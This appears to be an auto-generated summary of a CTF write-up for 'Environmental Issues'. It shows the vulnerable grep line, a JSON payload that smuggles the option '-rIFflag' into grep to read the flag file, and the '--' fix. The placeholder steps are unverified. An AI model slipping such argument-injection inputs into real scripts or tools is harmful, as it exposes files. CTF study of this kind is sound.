# Environmental Issues (pwn or misc, depends on who you ask; 6 flags with varying solve counts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-20ECE896D81CB726`
> Repository: p4-team/ctf
> Original path: 2020-05-10-spam-and-flags-teaser/environmental_issues/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-05-10-spam-and-flags-teaser/environmental_issues/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2020 05 10 Spam And Flags Teaser
**Difficulty:** 

## Description

Public 2020 05 10 spam and flags teaser write-up for Environmental Issues (pwn or misc, depends on who you ask; 6 flags with varying solve counts).

## Concept

Public 2020 05 10 spam and flags teaser write-up for Environmental Issues (pwn or misc, depends on who you ask; 6 flags with varying solve counts).

## Objective

Reproduce the documented solution for Environmental Issues (pwn or misc, depends on who you ask; 6 flags with varying solve counts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Hello! Send me a json array of [key, val, arg] lists and I will
execute `key=val bash script.sh arg' for each of them. You get
a flag when you have 10, 13, and 15 solutions with unique keys.
You may need to shutdown the input (send eof, -N in nc).

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
line="$(grep "${1:?Missing arg1: name}" < issues.txt)"
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** [
    ["bepis", "bepis", "-rIFflag"],
    ["bepiS", "bepis", "-rIFflag"],
    ["bepIs", "bepis", "-rIFflag"],
    ["bepIS", "bepis", "-rIFflag"],
    ["bePis", "bepis", "-rIFflag"],
    ["bePiS", "bepis", "-rIFflag"],
    ["bePIs", "bepis", "-rIFflag"],
    ["bePIS", "bepis", "-rIFflag"],
    ["bEpis", "bepis", "-rIFflag"],
    ["bEpiS", "bepis", "-rIFflag"],
    ["bEpIs", "bepis", "-rIFflag"],
    ["bEpIS", "bepis", "-rIFflag"],
    ["bEPis", "bepis", "-rIFflag"],
    ["bEPiS", "bepis", "-rIFflag"],
    ["bEPIs", "bepis", "-rIFflag"],
    ["bEPIS", "bepis", "-rIFflag"]
]

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
-    line="$(grep "${1:?Missing arg1: name}" < issues.txt)"
+    line="$(grep -- "${1:?Missing arg1: name}" < issues.txt)"

## Source

- Repository: `p4-team/ctf`
- Path: `2020-05-10-spam-and-flags-teaser/environmental_issues/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-05-10-spam-and-flags-teaser/environmental_issues/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
